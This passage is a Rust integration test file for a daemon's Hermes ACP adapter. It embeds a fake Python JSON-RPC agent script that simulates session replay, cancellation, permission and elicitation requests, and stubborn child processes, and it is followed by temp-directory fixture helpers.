//! #102 integration tests: Hermes interactions, cancel, session/load
//! dedup and `NeedsVerification`.
//!
//! Every test drives the real adapter (`launch_hermes_with`) against an
//! isolated fake ACP stdio agent whose wire behaviour mirrors the shapes
//! recorded by the real `hermes-acp` 1.0.0 probe (`.scratch/gates/hermes-102`).
//! No credential is read, written or asserted. Pure fake/parse boundaries are
//! labelled as such in the test names and comments; the real-Hermes
//! run-and-prove is executed separately by the scheduler against the PR head.

use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::atomic::{AtomicU64, Ordering};
use std::time::{Duration, Instant};

use clowder_daemon::acp::gateway::{
    GatewayOwnership, GatewayResidual, OwnedProcessRole, classify_residual, home_owner_generation,
    stale_gateway_files,
};
use clowder_daemon::acp::interaction::QuestionMode;
use clowder_daemon::acp::recovery::REPLAY_LEDGER_FILE;
use clowder_daemon::acp::{
    ACP_MAX_REPLAY_FRAMES, AcpClient, AcpError, AcpTurnFrame, HERMES_SESSIONS_DIR,
    HermesLaunchOptions, cleanup_hermes_home_processes, find_hermes_home_processes,
    launch_hermes_with,
};
use clowder_daemon::adapter::{
    AdapterLaunchOptions, AdapterLaunchRequest, AdapterPurpose, AgentAdapter, BoundedStdioProcess,
    NativeTurnHandle, SessionAdoptRequest, SessionCreateRequest, StdioShutdownPolicy, TurnRequest,
};
use clowder_daemon::opencode::{
    AdapterError, AdapterEvent, FormState, ModelSelection, PermissionDecision, TurnStatus,
};
use clowder_daemon::targets::{
    ConfigSource, ConfigSourceKind, InstanceDef, current_system_account,
};
use serde_json::{Value, json};
use tempfile::TempDir;

static COUNTER: AtomicU64 = AtomicU64::new(1);

const PYTHON: &str = "/usr/bin/python3";
const FAKE_HERMES: &str = r#"#!/usr/bin/env python3
import json
import os
import pathlib
import shlex
import signal
import stat
import subprocess
import sys
import time

SCRIPT_DIR = pathlib.Path(__file__).resolve().parent
SCENARIO = json.loads((SCRIPT_DIR / "fake-scenario.json").read_text())
LOG_PATH = SCRIPT_DIR / "fake-requests.log"

DEFAULT_MODELS = {
    "availableModels": [
        {"modelId": "custom:fake-model", "name": "Fake Model"},
    ],
    "currentModelId": "custom:fake-model",
}
DEFAULT_CONFIG_OPTIONS = [
    {
        "id": "model",
        "name": "Model",
        "type": "select",
        "category": "model",
        "currentValue": "custom:fake-model",
        "options": [{"value": "custom:fake-model", "name": "Fake Model"}],
    },
    {
        "id": "reasoning_effort",
        "name": "Reasoning effort",
        "type": "select",
        "category": "thought_level",
        "currentValue": "default",
        "options": [
            {"value": "default", "name": "default"},
            {"value": "high", "name": "high"},
        ],
    },
]

STATE = {
    "session_id": SCENARIO.get("session_id", "fake-session-1"),
    "models": SCENARIO.get("models", DEFAULT_MODELS),
    "config_options": SCENARIO.get("config_options", DEFAULT_CONFIG_OPTIONS),
    "turn": 0,
    "list": list(SCENARIO.get("list_sessions", [])),
    "cancelled_prompt": None,
    "tool_id": None,
    "child": None,
}


def log(event):
    with open(LOG_PATH, "a", encoding="utf-8") as fh:
        fh.write(json.dumps(event, separators=(",", ":")) + "\n")


def send(obj):
    try:
        sys.stdout.buffer.write((json.dumps(obj, separators=(",", ":")) + "\n").encode())
        sys.stdout.buffer.flush()
    except Exception:
        pass


def notify(method, params=None):
    msg = {"jsonrpc": "2.0", "method": method}
    if params is not None:
        msg["params"] = params
    send(msg)


def respond(rid, result=None, error=None):
    msg = {"jsonrpc": "2.0", "id": rid}
    if error is not None:
        msg["error"] = error
    else:
        msg["result"] = result if result is not None else {}
    send(msg)


def spawn_children():
    configs = SCENARIO.get("children")
    pids_path = SCENARIO.get("pids_path")
    if not configs:
        return
    pids = []
    for item in configs:
        if item.get("ignore_sigterm"):
            code = "import signal,time; signal.signal(signal.SIGTERM, signal.SIG_IGN); time.sleep(120)"
        else:
            code = "import time; time.sleep(120)"
        proc = subprocess.Popen(
            [sys.executable, "-c", code],
            env=os.environ.copy(),
            start_new_session=True,
            stdin=subprocess.DEVNULL,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        pids.append(proc.pid)
    if pids_path:
        tmp = pathlib.Path(pids_path).with_suffix(".tmp")
        tmp.write_text(json.dumps(pids))
        tmp.replace(pids_path)


def provenance(session_id, parent=None):
    override = SCENARIO.get("provenance") or {}
    if "load" in SCENARIO and STATE.get("in_load"):
        override = SCENARIO["load"].get("provenance") or override
    return {
        "acpSessionId": override.get("acpSessionId", session_id),
        "currentHermesSessionId": override.get("currentHermesSessionId", session_id),
        "rootHermesSessionId": override.get("rootHermesSessionId", session_id),
        "parentHermesSessionId": override.get("parentHermesSessionId", parent),
        "sessionKind": override.get("sessionKind", "root"),
        "compressionDepth": override.get("compressionDepth", 0),
    }


def session_result(session_id, parent=None):
    result = {
        "_meta": {"hermes": {"sessionProvenance": provenance(session_id, parent)}},
        "modes": {"availableModes": [{"id": "default", "name": "Default"}]},
        "sessionId": session_id,
    }
    if STATE["models"] != "__omit__":
        result["models"] = STATE["models"]
    if STATE["config_options"] != "__omit__":
        result["configOptions"] = STATE["config_options"]
    return result


def user_chunk(sid, text):
    return {"sessionUpdate": "user_message_chunk", "content": {"type": "text", "text": text}}


def agent_chunk(sid, text):
    return {"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": text}}


def thought_chunk(sid, text):
    return {"sessionUpdate": "agent_thought_chunk", "content": {"type": "text", "text": text}}


def tool_call(sid, tool_id, kind="execute"):
    return {"sessionUpdate": "tool_call", "toolCallId": tool_id, "kind": kind, "title": "terminal: t", "status": "pending"}


def tool_update(sid, tool_id, status):
    return {"sessionUpdate": "tool_call_update", "toolCallId": tool_id, "status": status}


def replay_items(sid):
    load = SCENARIO.get("load", {})
    sequence = load.get("replay_sequence")
    if isinstance(sequence, list) and sequence:
        return list(sequence[min(max(STATE.get("load_calls", 1) - 1, 0), len(sequence) - 1)])
    if load.get("replay_from_cancelled_turn"):
        text = STATE["cancelled_prompt"] or ""
        tool_id = STATE["tool_id"] or "native-tool-1"
        variant = load.get("replay_variant", "ok")
        if variant == "missing":
            return [user_chunk(sid, "unrelated prompt")]
        items = [user_chunk(sid, text)]
        # Real Hermes 1.0.0 replays `agent_thought_chunk` items before the
        # tool call of a cancelled reasoning turn; they are not a body.
        if load.get("thoughts", True):
            items.append(thought_chunk(sid, "I should run "))
            items.append(thought_chunk(sid, "the sleep tool"))
        if variant == "assistant_body":
            items.append(agent_chunk(sid, "partial body"))
        items.append(tool_call(sid, tool_id))
        if variant == "duplicate_tool":
            items.append(tool_call(sid, tool_id))
        items.append(tool_update(sid, tool_id, "completed" if variant == "completed" else "failed"))
        return items
    return list(load.get("replay", []))


def handle_load(rid, params):
    load = SCENARIO.get("load", {})
    STATE["load_calls"] = STATE.get("load_calls", 0) + 1
    if load.get("error"):
        respond(rid, error={"code": -32603, "message": "Internal error", "data": {"details": load["error"]}})
        return
    sid = params.get("sessionId")
    STATE["in_load"] = True
    try:
        for index in range(int(load.get("replay_flood", 0) or 0)):
            notify("session/update", {"sessionId": sid, "update": {"sessionUpdate": "usage_update", "used": index}})
        for item in replay_items(sid):
            notify("session/update", {"sessionId": sid, "update": item})
        result = {}
        marker = load.get("session_id", "missing")
        if marker == "match":
            result["sessionId"] = sid
        elif marker == "different":
            result["sessionId"] = "fake-session-other"
        elif isinstance(marker, str) and marker != "missing":
            result["sessionId"] = marker
        result["_meta"] = {"hermes": {"sessionProvenance": provenance(sid)}}
        models_sequence = load.get("models_sequence")
        if isinstance(models_sequence, list) and models_sequence:
            index = min(max(STATE.get("load_calls", 1) - 1, 0), len(models_sequence) - 1)
            result["models"] = models_sequence[index]
        elif "models" in load:
            result["models"] = load["models"]
        elif STATE["models"] != "__omit__":
            result["models"] = STATE["models"]
        if "config_options" in load:
            result["configOptions"] = load["config_options"]
        elif isinstance(STATE["config_options"], list):
            result["configOptions"] = STATE["config_options"]
        respond(rid, result=result)
    finally:
        STATE["in_load"] = False


def read_line():
    raw = sys.stdin.buffer.readline()
    if not raw:
        return None
    try:
        return json.loads(raw)
    except Exception:
        return {}


def spawn_tool_child(tool):
    command = tool.get("spawn", "sleep 120")
    argv = ["/bin/sh", "-c", command]
    if tool.get("signal_log"):
        p = str(tool["signal_log"])
        pathlib.Path(p).write_text("")
        actions = "f.write('term'), f.flush()"
        if not tool.get("ignore_sigterm"):
            actions += ", os._exit(143)"
        code = (
            "import os,signal,time; "
            f"f=open({p!r},'a'); "
            f"signal.signal(signal.SIGTERM, lambda s,fr: ({actions})); "
            "time.sleep(120)"
        )
        argv = ["/usr/bin/python3", "-c", code]
    elif tool.get("ignore_sigterm"):
        command = "/usr/bin/python3 -c \"import signal,time; signal.signal(signal.SIGTERM, signal.SIG_IGN); time.sleep(120)\""
        argv = ["/bin/sh", "-c", command]
    proc = subprocess.Popen(
        argv,
        env=os.environ.copy(),
        start_new_session=True,
        stdin=subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    STATE["child"] = proc
    pids_path = tool.get("pids_path")
    if pids_path:
        tmp = pathlib.Path(pids_path).with_suffix(".tmp")
        tmp.write_text(json.dumps([proc.pid]))
        tmp.replace(pids_path)
    return proc


def install_agent_signal_log():
    path = SCENARIO.get("agent_signal_log")
    if not path:
        return
    pathlib.Path(path).write_text("")

    def handle(signum, frame):
        with open(path, "a", encoding="utf-8") as fh:
            fh.write("term")
        os._exit(143)

    signal.signal(signal.SIGTERM, handle)


def after_minus_32601(rid, sid):
    mode = (SCENARIO.get("prompt") or {}).get("after_minus32601", "end_turn")
    if mode == "hang":
        while read_line() is not None:
            pass
        return
    if mode.startswith("end_turn_after:"):
        time.sleep(float(mode.split(":", 1)[1]))
    respond(rid, result={"stopReason": "end_turn", "usage": {"totalTokens": 1}})


def permission_params(prompt, sid):
    perm = prompt.get("permission", {})
    return {
        "sessionId": 12345 if perm.get("session_id_type") == "number" else sid,
        "toolCall": {
            "toolCallId": perm.get("tool_call_id", "native-perm-1"),
            "title": perm.get("title", "Approve edit: out.txt"),
            "kind": perm.get("kind", "edit"),
            "status": "pending",
            "content": perm.get("content", [{"type": "diff", "path": "out.txt"}]),
        },
        "options": perm.get("options", [
            {"optionId": "allow_once", "kind": "allow_once", "name": "Allow once"},
            {"optionId": "deny", "kind": "reject_once", "name": "Deny"},
        ]),
    }


def elicit_params(prompt, sid):
    el = prompt.get("elicit", {})
    return {
        "sessionId": sid,
        "mode": el.get("mode", "form"),
        "message": el.get("message", "Which color do you prefer?"),
        "requestedSchema": {
            "type": "object",
            "properties": {"answer": {"type": "string", "enum": el.get("enum", ["red (Recommended)", "blue"])}},
            "required": ["answer"],
        },
    }


def current_prompt():
    scripts = SCENARIO.get("prompt_scripts")
    if isinstance(scripts, list) and scripts:
        return scripts[min(STATE["turn"], len(scripts) - 1)]
    return SCENARIO.get("prompt", {})


def handle_prompt(rid, params):
    prompt = current_prompt()
    behavior = prompt.get("behavior", "text")
    sid = params.get("sessionId")
    STATE["turn"] += 1
    text = ""
    for block in params.get("prompt", []):
        if isinstance(block, dict) and isinstance(block.get("text"), str):
            text += block["text"]
    if behavior == "hang":
        tool = prompt.get("tool", {})
        if tool.get("spawn"):
            spawn_tool_child(tool)
        log({"event": "prompt_hang", "spawn": bool(tool.get("spawn"))})
        while read_line() is not None:
            pass
        return
    if behavior == "tool_wait_cancel":
        tool = prompt.get("tool", {})
        tool_id = tool.get("id", "native-tool-1")
        STATE["tool_id"] = tool_id
        STATE["cancelled_prompt"] = text
        notify("session/update", {"sessionId": sid, "update": tool_call(sid, tool_id, tool.get("kind", "execute"))})
        if tool.get("spawn"):
            spawn_tool_child(tool)
        while True:
            msg = read_line()
            if msg is None:
                return
            method = msg.get("method")
            if method == "session/cancel":
                log({"event": "cancel_received", "params": msg.get("params") or {}})
                log({"notification": method, "params": msg.get("params") or {}})
                break
            log({"event": "unexpected_during_tool", "msg": msg})
        if tool.get("after_cancel", prompt.get("after_cancel")) == "hang":
            # Upstream never answers the prompt after the cancel (hung agent).
            log({"event": "cancel_then_hang"})
            while read_line() is not None:
                pass
            return
        child = STATE.get("child")
        if child is not None and tool.get("kill_on_cancel", True):
            child.terminate()
            try:
                child.wait(timeout=2)
            except Exception:
                pass
        notify("session/update", {"sessionId": sid, "update": tool_update(sid, tool_id, "failed")})
        respond(rid, result={"stopReason": "cancelled", "usage": {"totalTokens": 7}})
        return
    if behavior == "permission_duplicate":
        # The same wire id twice inside one turn: the adapter must refuse the
        # duplicate (-32601) and keep the first request pending. Two replies
        # arrive on the wire: the refusal and the decision for the original.
        perm = prompt.get("permission", {})
        wire_id = perm.get("wire_id", 9001)
        wire_params = permission_params(prompt, sid)
        tool_id = wire_params["toolCall"]["toolCallId"]
        notify("session/update", {"sessionId": sid, "update": tool_call(sid, tool_id, wire_params["toolCall"]["kind"])})
        for _ in range(2):
            send({"jsonrpc": "2.0", "id": wire_id, "method": "session/request_permission", "params": wire_params})
        decision = None
        for index in range(2):
            reply = read_line()
            if reply is None:
                return
            log({"event": "server_request_reply", "method": "session/request_permission", "reply": reply, "duplicate_probe": index})
            if reply.get("method") == "session/cancel":
                log({"event": "cancel_received", "params": reply.get("params") or {}})
                notify("session/update", {"sessionId": sid, "update": tool_update(sid, tool_id, "failed")})
                respond(rid, result={"stopReason": "cancelled", "usage": {"totalTokens": 7}})
                return
            if "result" in reply:
                decision = reply["result"]
        if decision is None:
            return
        outcome = decision.get("outcome") or {}
        allowed = outcome.get("optionId") == "allow_once"
        if allowed and prompt.get("side_effect_marker"):
            pathlib.Path(prompt["side_effect_marker"]).write_text("written")
        notify("session/update", {"sessionId": sid, "update": tool_update(sid, tool_id, "completed" if allowed else "failed")})
        respond(rid, result={"stopReason": "end_turn", "usage": {"totalTokens": 3}})
        return
    if behavior == "permission_after_cancel":
        # The agent waits for the user's stop, then sends a server request
        # anyway: a late request must be refused, never registered.
        tool_id = prompt.get("tool", {}).get("id", "native-perm-late")
        notify("session/update", {"sessionId": sid, "update": tool_call(sid, tool_id, "execute")})
        while True:
            msg = read_line()
            if msg is None:
                return
            if msg.get("method") == "session/cancel":
                log({"event": "cancel_received", "params": msg.get("params") or {}})
                break
        send({"jsonrpc": "2.0", "id": 9001, "method": "session/request_permission", "params": permission_params(prompt, sid)})
        reply = read_line()
        if reply is None:
            return
        log({"event": "server_request_reply", "method": "session/request_permission", "reply": reply, "late_after_cancel": True})
        notify("session/update", {"sessionId": sid, "update": tool_update(sid, tool_id, "failed")})
        respond(rid, result={"stopReason": "cancelled", "usage": {"totalTokens": 7}})
        return
    if behavior == "permission_reuse_after_reply":
        # The same wire id is reused inside the same turn after its first
        # request was already answered: it must be refused with -32601 and
        # never surface a second event.
        perm = prompt.get("permission", {})
        wire_id = perm.get("wire_id", 9001)
        wire_params = permission_params(prompt, sid)
        tool_id = wire_params["toolCall"]["toolCallId"]
        notify("session/update", {"sessionId": sid, "update": tool_call(sid, tool_id, wire_params["toolCall"]["kind"])})
        send({"jsonrpc": "2.0", "id": wire_id, "method": "session/request_permission", "params": wire_params})
        reply = read_line()
        if reply is None:
            return
        log({"event": "server_request_reply", "method": "session/request_permission", "reply": reply, "reuse_probe": 0})
        outcome = ((reply.get("result") or {}).get("outcome") or {})
        allowed = outcome.get("optionId") == "allow_once"
        if allowed and prompt.get("side_effect_marker"):
            pathlib.Path(prompt["side_effect_marker"]).write_text("written")
        notify("session/update", {"sessionId": sid, "update": tool_update(sid, tool_id, "completed" if allowed else "failed")})
        time.sleep(float(prompt.get("reuse_delay", 0.05)))
        send({"jsonrpc": "2.0", "id": wire_id, "method": "session/request_permission", "params": wire_params})
        reply2 = read_line()
        if reply2 is None:
            return
        log({"event": "server_request_reply", "method": "session/request_permission", "reply": reply2, "reuse_probe": 1})
        respond(rid, result={"stopReason": "end_turn", "usage": {"totalTokens": 3}})
        return
    if behavior == "permission_then_unknown_then_duplicate":
        # First a pending permission, then an unknown request whose -32601
        # starts the bounded wait, then the same permission wire id again
        # (duplicate refusal): the duplicate refusal must not reset/extend the
        # earlier deadline.
        perm = prompt.get("permission", {})
        wire_id = perm.get("wire_id", 9001)
        wire_params = permission_params(prompt, sid)
        tool_id = wire_params["toolCall"]["toolCallId"]
        notify("session/update", {"sessionId": sid, "update": tool_call(sid, tool_id, wire_params["toolCall"]["kind"])})
        send({"jsonrpc": "2.0", "id": wire_id, "method": "session/request_permission", "params": wire_params})
        time.sleep(float(prompt.get("unknown_delay", 0.05)))
        send({"jsonrpc": "2.0", "id": 7001, "method": "fs/read_text_file", "params": {"sessionId": sid, "path": "x"}})
        time.sleep(float(prompt.get("duplicate_delay", 0.5)))
        send({"jsonrpc": "2.0", "id": wire_id, "method": "session/request_permission", "params": wire_params})
        while True:
            reply = read_line()
            if reply is None:
                return
            log({"event": "server_request_reply", "method": "session/request_permission", "reply": reply, "deadline_probe": True})
    if behavior == "permission_then_cross_type_duplicate":
        # The same raw wire id is reused across interaction types in one turn:
        # permission first, then elicitation/create. The second request must be
        # refused with -32601 before parsing/registration; only the original
        # permission receives a decision.
        perm = prompt.get("permission", {})
        wire_id = perm.get("wire_id", 424242)
        wire_params = permission_params(prompt, sid)
        tool_id = wire_params["toolCall"]["toolCallId"]
        notify("session/update", {"sessionId": sid, "update": tool_call(sid, tool_id, wire_params["toolCall"]["kind"])})
        send({"jsonrpc": "2.0", "id": wire_id, "method": "session/request_permission", "params": wire_params})
        send({"jsonrpc": "2.0", "id": wire_id, "method": "elicitation/create", "params": elicit_params(prompt, sid)})
        decision = None
        for index in range(2):
            reply = read_line()
            if reply is None:
                return
            log({"event": "server_request_reply", "reply": reply, "cross_type_probe": index})
            if reply.get("method") == "session/cancel":
                log({"event": "cancel_received", "params": reply.get("params") or {}})
                notify("session/update", {"sessionId": sid, "update": tool_update(sid, tool_id, "failed")})
                respond(rid, result={"stopReason": "cancelled", "usage": {"totalTokens": 7}})
                return
            if "result" in reply:
                decision = reply["result"]
        if decision is None:
            return
        outcome = decision.get("outcome") or {}
        allowed = outcome.get("optionId") == "allow_once"
        if allowed and prompt.get("side_effect_marker"):
            pathlib.Path(prompt["side_effect_marker"]).write_text("written")
        notify("session/update", {"sessionId": sid, "update": tool_update(sid, tool_id, "completed" if allowed else "failed")})
        respond(rid, result={"stopReason": "end_turn", "usage": {"totalTokens": 3}})
        return
    if behavior == "typed_wire_ids_distinct":
        # JSON number 1 and JSON string "1" are distinct raw wire ids and may
        # both be registered in the same turn.
        wire_params = permission_params(prompt, sid)
        tool_id = wire_params["toolCall"]["toolCallId"]
        notify("session/update", {"sessionId": sid, "update": tool_call(sid, tool_id, wire_params["toolCall"]["kind"])})
        send({"jsonrpc": "2.0", "id": 1, "method": "session/request_permission", "params": wire_params})
        send({"jsonrpc": "2.0", "id": "1", "method": "elicitation/create", "params": elicit_params(prompt, sid)})
        permission_reply = None
        elicitation_reply = None
        for index in range(2):
            reply = read_line()
            if reply is None:
                return
            log({"event": "server_request_reply", "reply": reply, "typed_probe": index})
            if reply.get("method") == "session/cancel":
                log({"event": "cancel_received", "params": reply.get("params") or {}})
                notify("session/update", {"sessionId": sid, "update": tool_update(sid, tool_id, "failed")})
                respond(rid, result={"stopReason": "cancelled", "usage": {"totalTokens": 7}})
                return
            reply_id = reply.get("id")
            if isinstance(reply_id, bool):
                continue
            if isinstance(reply_id, int):
                permission_reply = reply
            elif isinstance(reply_id, str):
                elicitation_reply = reply
        permission_result = (permission_reply or {}).get("result") or {}
        elicitation_result = (elicitation_reply or {}).get("result") or {}
        permission_allowed = (permission_result.get("outcome") or {}).get("optionId") == "allow_once"
        elicitation_ok = elicitation_result.get("action") == "accept"
        if permission_allowed and prompt.get("side_effect_marker"):
            pathlib.Path(prompt["side_effect_marker"]).write_text("written")
        status = "completed" if permission_allowed and elicitation_ok else "failed"
        notify("session/update", {"sessionId": sid, "update": tool_update(sid, tool_id, status)})
        respond(rid, result={"stopReason": "end_turn", "usage": {"totalTokens": 3}})
        return
    if behavior in ("permission", "elicit"):
        if behavior == "permission":
            wire_id, method, wire_params = prompt.get("permission", {}).get("wire_id", 9001), "session/request_permission", permission_params(prompt, sid)
        else:
            wire_id, method, wire_params = 9002, "elicitation/create", elicit_params(prompt, sid)
        tool_id = "native-perm-1" if behavior == "permission" else "native-elicit-1"
        kind = wire_params["toolCall"]["kind"] if behavior == "permission" else "other"
        notify("session/update", {"sessionId": sid, "update": tool_call(sid, tool_id, kind)})
        send({"jsonrpc": "2.0", "id": wire_id, "method": method, "params": wire_params})
        reply = read_line()
        if reply is None:
            return
        if reply.get("method") == "session/cancel":
            # The user stopped the turn while the approval was pending: the
            # agent abandons the tool (or hangs, when asked to).
            log({"event": "cancel_received", "params": reply.get("params") or {}})
            log({"notification": "session/cancel", "params": reply.get("params") or {}})
            if prompt.get("after_cancel") == "hang":
                log({"event": "cancel_then_hang"})
                while read_line() is not None:
                    pass
                return
            notify("session/update", {"sessionId": sid, "update": tool_update(sid, tool_id, "failed")})
            respond(rid, result={"stopReason": "cancelled", "usage": {"totalTokens": 7}})
            return
        log({"event": "server_request_reply", "method": method, "reply": reply})
        if "error" in reply:
            after_minus_32601(rid, sid)
            return
        result = reply.get("result") or {}
        outcome = result.get("outcome") or {}
        action = result.get("action")
        allowed = outcome.get("optionId") in ("allow_once", "choice-0", "choice-1") or action == "accept"
        marker = prompt.get("side_effect_marker")
        if allowed:
            if marker:
                pathlib.Path(marker).write_text("written")
            notify("session/update", {"sessionId": sid, "update": tool_update(sid, tool_id, "completed")})
        else:
            notify("session/update", {"sessionId": sid, "update": tool_update(sid, tool_id, "failed")})
        for chunk in prompt.get("chunks", ["done"]):
            notify("session/update", {"sessionId": sid, "update": agent_chunk(sid, chunk)})
        respond(rid, result={"stopReason": "end_turn", "usage": {"totalTokens": 3}})
        return
    if behavior == "unknown_then_permission":
        # An unanswerable request first (-32601), then a legitimate approval:
        # the stall bound of the first must not cut the reading window of the
        # second.
        send({"jsonrpc": "2.0", "id": 7001, "method": "fs/read_text_file", "params": {"sessionId": sid, "path": "x"}})
        reply = read_line()
        if reply is None:
            return
        log({"event": "server_request_reply", "method": "fs/read_text_file", "reply": reply})
        notify("session/update", {"sessionId": sid, "update": tool_call(sid, "native-perm-1", "edit")})
        send({"jsonrpc": "2.0", "id": 9001, "method": "session/request_permission", "params": permission_params(prompt, sid)})
        reply = read_line()
        if reply is None:
            return
        log({"event": "server_request_reply", "method": "session/request_permission", "reply": reply})
        result = (reply.get("result") or {}).get("outcome") or {}
        status = "completed" if result.get("optionId") == "allow_once" else "failed"
        notify("session/update", {"sessionId": sid, "update": tool_update(sid, "native-perm-1", status)})
        notify("session/update", {"sessionId": sid, "update": agent_chunk(sid, "done")})
        respond(rid, result={"stopReason": "end_turn", "usage": {"totalTokens": 3}})
        return
    if behavior == "unknown_request":
        method = prompt.get("method", "fs/read_text_file")
        for index in range(int(prompt.get("repeat", 1))):
            if index and prompt.get("repeat_delay"):
                time.sleep(float(prompt["repeat_delay"]))
            send({"jsonrpc": "2.0", "id": 7001 + index, "method": method, "params": {"sessionId": sid, "path": "x"}})
            reply = read_line()
            if reply is None:
                return
            log({"event": "server_request_reply", "method": method, "reply": reply})
        after_minus_32601(rid, sid)
        return
    for chunk in prompt.get("chunks", ["hello-", "world"]):
        notify("session/update", {"sessionId": sid, "update": agent_chunk(sid, chunk)})
    respond(rid, result={"stopReason": prompt.get("stop_reason", "end_turn"), "usage": {"totalTokens": 2}})


def handle_fork(rid, params):
    fork = SCENARIO.get("fork", {})
    mode = fork.get("mode", "ok")
    cwd = params.get("cwd")
    if mode == "ok":
        child = fork.get("child_id", "fake-child")
        STATE["list"].append({"sessionId": child, "cwd": cwd})
        STATE["in_load"] = False
        if fork.get("no_models"):
            STATE["models"] = "__omit__"
        result = session_result(child, params.get("sessionId"))
        STATE["models"] = DEFAULT_MODELS
        result["_meta"] = {"hermes": {"sessionProvenance": provenance(child, params.get("sessionId"))}}
        respond(rid, result=result)
        return
    if mode == "ok_with_extra":
        child = fork.get("child_id", "fake-child")
        STATE["list"].append({"sessionId": child, "cwd": cwd})
        for orphan in fork.get("orphan_ids", ["fake-extra"]):
            STATE["list"].append({"sessionId": orphan, "cwd": cwd})
        STATE["in_load"] = False
        result = session_result(child, params.get("sessionId"))
        result["_meta"] = {"hermes": {"sessionProvenance": provenance(child, params.get("sessionId"))}}
        respond(rid, result=result)
        return
    if mode == "error_orphan":
        for orphan in fork.get("orphan_ids", ["fake-orphan"]):
            STATE["list"].append({"sessionId": orphan, "cwd": cwd})
    respond(rid, error={"code": -32603, "message": "Internal error", "data": {"details": "invalid_params"}})


def handle_request(msg):
    rid = msg.get("id")
    method = msg.get("method")
    params = msg.get("params") or {}
    log({"method": method, "params": params, "id": rid})
    if method == "initialize":
        caps = params.get("clientCapabilities") or {}
        log({"event": "client_capabilities", "elicitation_form": bool((caps.get("elicitation") or {}).get("form"))})
        early = SCENARIO.get("pre_initialize_request")
        if early:
            # Server request sent before the initialize response (#97/#102 B1:
            # the transport must still answer -32601 and finish the handshake).
            send({"jsonrpc": "2.0", "id": 7000, "method": early, "params": {"sessionId": "x", "path": "y"}})
            reply = read_line()
            log({"event": "server_request_reply", "method": early, "reply": reply})
        spawn_children()
        result = SCENARIO.get("initialize_result") or {
            "protocolVersion": 1,
            "agentInfo": {"name": "fake-hermes", "version": "1.0.0"},
            "agentCapabilities": {
                "loadSession": SCENARIO.get("load_session", True),
                "promptCapabilities": {"image": False},
                "sessionCapabilities": {"list": {}},
            },
            "authMethods": [],
        }
        respond(rid, result=result)
        return
    if method == "initialized":
        return
    if method == "session/new":
        STATE["list"].append({"sessionId": STATE["session_id"], "cwd": params.get("cwd")})
        respond(rid, result=session_result(STATE["session_id"]))
        return
    if method == "session/set_config_option":
        configs = STATE["config_options"]
        cid = params.get("configId")
        val = params.get("value")
        if isinstance(configs, list):
            for option in configs:
                if option.get("id") == cid:
                    option["currentValue"] = val
        respond(rid, result={"configOptions": configs})
        return
    if method == "session/list":
        respond(rid, result={"sessions": STATE["list"]})
        return
    if method == "session/load" or method == "session/resume":
        handle_load(rid, params)
        return
    if method == "session/fork":
        handle_fork(rid, params)
        return
    if method == "session/prompt":
        handle_prompt(rid, params)
        return
    if method == "session/cancel":
        log({"event": "cancel_outside_prompt", "params": params})
        return
    if rid is None:
        return
    respond(rid, error={"code": -32601, "message": "Method not found"})


def main():
    install_agent_signal_log()
    for raw in sys.stdin.buffer:
        if not raw.strip():
            continue
        try:
            msg = json.loads(raw)
        except Exception:
            continue
        if not isinstance(msg, dict):
            continue
        method = msg.get("method")
        if not isinstance(method, str):
            log({"event": "response_from_client", "id": msg.get("id"), "has_error": "error" in msg, "has_result": "result" in msg})
            continue
        if "id" not in msg:
            log({"notification": method, "params": msg.get("params") or {}})
        handle_request(msg)


if __name__ == "__main__":
    try:
        main()
    except Exception:
        import traceback
        log({"event": "fake_crash", "traceback": traceback.format_exc()[-2000:]})
        raise
"#;

fn account() -> String {
    current_system_account().unwrap()
}

fn temp_workdir() -> TempDir {
    let base = Path::new("/tmp/opencode");
    if base.is_dir() {
        tempfile::Builder::new()
            .prefix("clowder-hermes-102-")
            .tempdir_in(base)
            .unwrap()
    } else {
        tempfile::tempdir().unwrap()
    }
}

fn write_fake(dir: &Path, scenario: &Value) -> PathBuf {
    std::fs::create_dir_all(dir).unwrap();
    let script = dir.join("fake-hermes-acp");
    std::fs::write(&script, FAKE_HERMES).unwrap();
    std::fs::write(
        dir.join("fake-scenario.json"),
        serde_json::to_vec(scenario).unwrap(),
    )
    .unwrap();
    script
}

fn read_log(path: &Path) -> Vec<Value> {
    let Ok(text) = std::fs::read_to_string(path) else {
        return Vec::new();
    };
    text.lines()
        .filter_map(|line| serde_json::from_str(line).ok())
        .collect()
}

struct Fixture {
    _work: TempDir,
    workspace: PathBuf,
    other_workspace: PathBuf,
    root: PathBuf,
    script: PathBuf,
    log_path: PathBuf,
    pids_path: PathBuf,
    marker_path: PathBuf,
    def: InstanceDef,
    model: ModelSelection,
}

fn make_fixture(scenario: &Value, clarify_explicit: bool) -> Fixture {
    let extra = clarify_explicit
        .then(|| "platform_toolsets:\n  acp:\n    - hermes-acp\n    - clarify\n".to_owned());
    make_fixture_with_config(scenario, extra)
}

/// `extra` is appended verbatim to the read-only Hermes config source, so
/// tests can vary the `platform_toolsets` spelling (or pad the file).
fn make_fixture_with_config(scenario: &Value, extra: Option<String>) -> Fixture {
    let work = temp_workdir();
    let base = work.path();
    let workspace = base.join("workspace");
    let other = base.join("other-workspace");
    std::fs::create_dir_all(&workspace).unwrap();
    std::fs::create_dir_all(&other).unwrap();
    let workspace = std::fs::canonicalize(&workspace).unwrap();
    let other_workspace = std::fs::canonicalize(&other).unwrap();

    let fake_dir = base.join("fake");
    let log_path = fake_dir.join("fake-requests.log");
    let pids_path = base.join("child-pids.json");
    let marker_path = workspace.join("side-effect.txt");
    // Inject fixture-owned paths into the scenario so tests never hardcode
    // temp paths: child pid files and the permission side-effect marker.
    let mut scenario = scenario.clone();
    if let Some(object) = scenario.as_object_mut() {
        if object.get("children").is_some_and(Value::is_array) {
            object.insert("pids_path".into(), json!(pids_path));
        }
        let inject = |prompt: &mut Value| {
            if let Some(tool) = prompt.get_mut("tool")
                && tool.get("spawn").is_some()
                && tool.get("pids_path").is_none()
                && let Some(tool) = tool.as_object_mut()
            {
                tool.insert("pids_path".into(), json!(pids_path));
            }
            if let Some(prompt) = prompt.as_object_mut() {
                prompt.insert("side_effect_marker".into(), json!(marker_path));
            }
        };
        if let Some(prompt) = object.get_mut("prompt") {
            inject(prompt);
        }
        if let Some(scripts) = object
            .get_mut("prompt_scripts")
            .and_then(Value::as_array_mut)
        {
            for prompt in scripts {
                inject(prompt);
            }
